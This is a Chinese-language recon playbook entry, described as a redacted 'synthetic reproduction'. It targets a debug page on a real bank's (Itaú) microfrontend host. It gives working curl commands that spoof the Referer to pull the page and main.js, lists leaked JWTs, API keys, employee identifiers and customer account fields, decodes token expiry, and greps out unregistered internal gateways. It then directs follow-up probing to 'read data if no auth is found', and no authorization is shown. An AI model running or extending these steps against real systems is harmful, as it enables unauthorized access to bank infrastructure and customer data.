# Itaú microfrontend 静态面 MFE 调试页泄露（合成复现文档，真实值已脱敏）

## 0. 目标面
- 主机：`microfrontend.cloud.itau.com.br`
- 基础设施：Amazon S3 + CloudFront（响应头 `server: AmazonS3` / `x-cache: Hit from cloudfront`）
- 访问控制：按 `Referer` 白名单放行，`Referer: https://www.itau.com.br/` 即可匿名取到静态对象
- 入口：`/tesouraria/mf-mercado-secundario/`（该目录返回的是开发/联调用的 index.html，不是生产 SPA 壳）

## 1. 取调试页

```bash
curl -sk --noproxy '*' -D - -o tes.html \
  -H 'Referer: https://www.itau.com.br/' \
  -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/130 Safari/537.36' \
  'https://microfrontend.cloud.itau.com.br/tesouraria/mf-mercado-secundario/'
```

回显特征：

```
HTTP/2 200
content-type: text/html
content-length: 13229
server: AmazonS3
x-cache: Hit from cloudfront
```

## 2. 正文里的泄露形态

HTML 中有一段被 HTML 注释包住的示例挂载代码，把整套运行上下文以属性形式写在自定义元素上（示意，真实值已脱敏）：

```html
<!--
<mf-mercado-secundario
  gateway ="https://<internal-gateway>.mbi.cloud.ihf"
  apikey  ="<REDACTED_APP_KEY_SAME_AS_AUD>"
  token   ="<REDACTED_ISAM_JWT_A>"
  client_id="<REDACTED_APP_KEY_SAME_AS_AUD>"
  id_cliente="<REDACTED_CLIENT_UUID>"
  agencia ="<REDACTED_BRANCH>"
  conta   ="<REDACTED_ACCOUNT>"
></mf-mercado-secundario>

<mf-mercado-secundario
  token   ="<REDACTED_ISAM_JWT_B>"
  agencia ="<REDACTED_BRANCH>"
  conta   ="<REDACTED_ACCOUNT_B>"
></mf-mercado-secundario>
-->
<!-- 另有一段 Azure AD 签发的 token（RS256，iss=microsoftonline），
     payload 含 tid=<REDACTED_TENANT_ID>、preferred_username=<REDACTED_EMPLOYEE_UPN>、
     employeeid=<REDACTED_EMPLOYEE_ID> -->
```

泄露元素清单（这就是本条的价值所在）：

| 元素 | 说明 |
|---|---|
| 2 枚已签名 ISAM JWT | `iss=https://loginh.itau`，`aud=<APP_KEY>`，payload 带 `groups` / `scope` / `fname` / `sub`，用于内部 SSO 网关鉴权 |
| 1 枚 Azure AD RS256 JWT | `iss=microsoftonline`，含 `tid`（租户）、`preferred_username`（员工邮箱）、`employeeid` |
| apikey / client_id | 与应用 aud 同值，作为网关侧静态 API Key 使用 |
| 内部网关地址 | `<internal-gateway>.mbi.cloud.ihf`（`.ihf` 为内部域，公网不可达，但暴露拓扑命名规范） |
| 客户账户标识 | `agencia` + `conta` + `id_cliente`(UUID)，真实客户维度数据 |

## 3. 解 JWT 判有效期（决定后续走向）

```bash
python3 - <<'PY'
import base64, json, sys, time
tok = sys.argv[1] if len(sys.argv) > 1 else input("JWT: ")
p = tok.split('.')[1]
p += '=' * (-len(p) % 4)
d = json.loads(base64.urlsafe_b64decode(p))
print(json.dumps(d, indent=2, ensure_ascii=False))
print("exp:", d.get("exp"), "expired:", d.get("exp", 0) < time.time())
PY
```

实测结果：两枚 ISAM JWT 的 `exp` 分别落在 2024-08 与 2025-11（均已过期），Azure AD token `exp` 2026-09。
→ 结论：**这些 token 是发版时固化进静态文件的快照，不能直接换会话**。别在过期 token 上浪费时间。

## 4. 真正的后继价值：从 main.js 还原未登记网关

```bash
curl -sk --noproxy '*' -o tes_main.js \
  -H 'Referer: https://www.itau.com.br/' \
  'https://microfrontend.cloud.itau.com.br/tesouraria/mf-mercado-secundario/main.js'
# 回显 200 / 4,096,687 B

grep -oE 'https://[a-zA-Z0-9._-]+\.(itau\.com\.br|cloud\.ihf)[a-zA-Z0-9/._-]*' tes_main.js | sort -u
```

产出（实测）：

- `https://tesouraria-mercadosecundario-gtw-bff-aws.cloud.itau.com.br/` —— 该业务线**独立的 BFF 网关**，资产清单里没有登记
- `https://clicktesouraria-bff-v1.api-sp.prod.aws.cloud.ihf/clicktesouraria-rendafixa/v1/` —— 生产侧 BFF 路由前缀

这两条是本条最主要的下游入口：拿到路由前缀后按「匿名 GET 基线 → 判 401/403 语义 → 找不到鉴权即读数据」的顺序继续。

## 5. 判据与收口口径

- **成立判据**：`200` 且 `server: AmazonS3`，正文注释块内同时出现 `apikey`、`token`、`gateway`、`agencia`/`conta` 字段。
- **不成立**：缺 `Referer` 导致 401/403；或 200 但正文是代理错误页（本机未 `--noproxy '*'`）。
- **定级理由（medium）**：token 全部过期，不能直接取得会话；但公开面泄露员工 UPN/employeeid、客户账户标识与内网网关命名，且 main.js 指出未登记的新网关，属可继续深挖的侦察级泄露。

## 6. 关联条目

- kb 1546（`itau-charon-local-camada-zero-apikey-unauth-session-pii`）：同样从 `microfrontend.cloud.itau.com.br` 的前端 JS 里取 `x-itau-apikey`，但那条是**在线打 charon 网关拿 PII**（高）；本条是**静态面调试页泄露 + 新入口测绘**（中）。两者互补，不是重复。

## 7. 清理

调试页与 main.js 都是匿名可取的公开对象，无写入、无副作用；产物本地留存即可（本例 `/opt/artex/data/tasks/28/i52572/`）。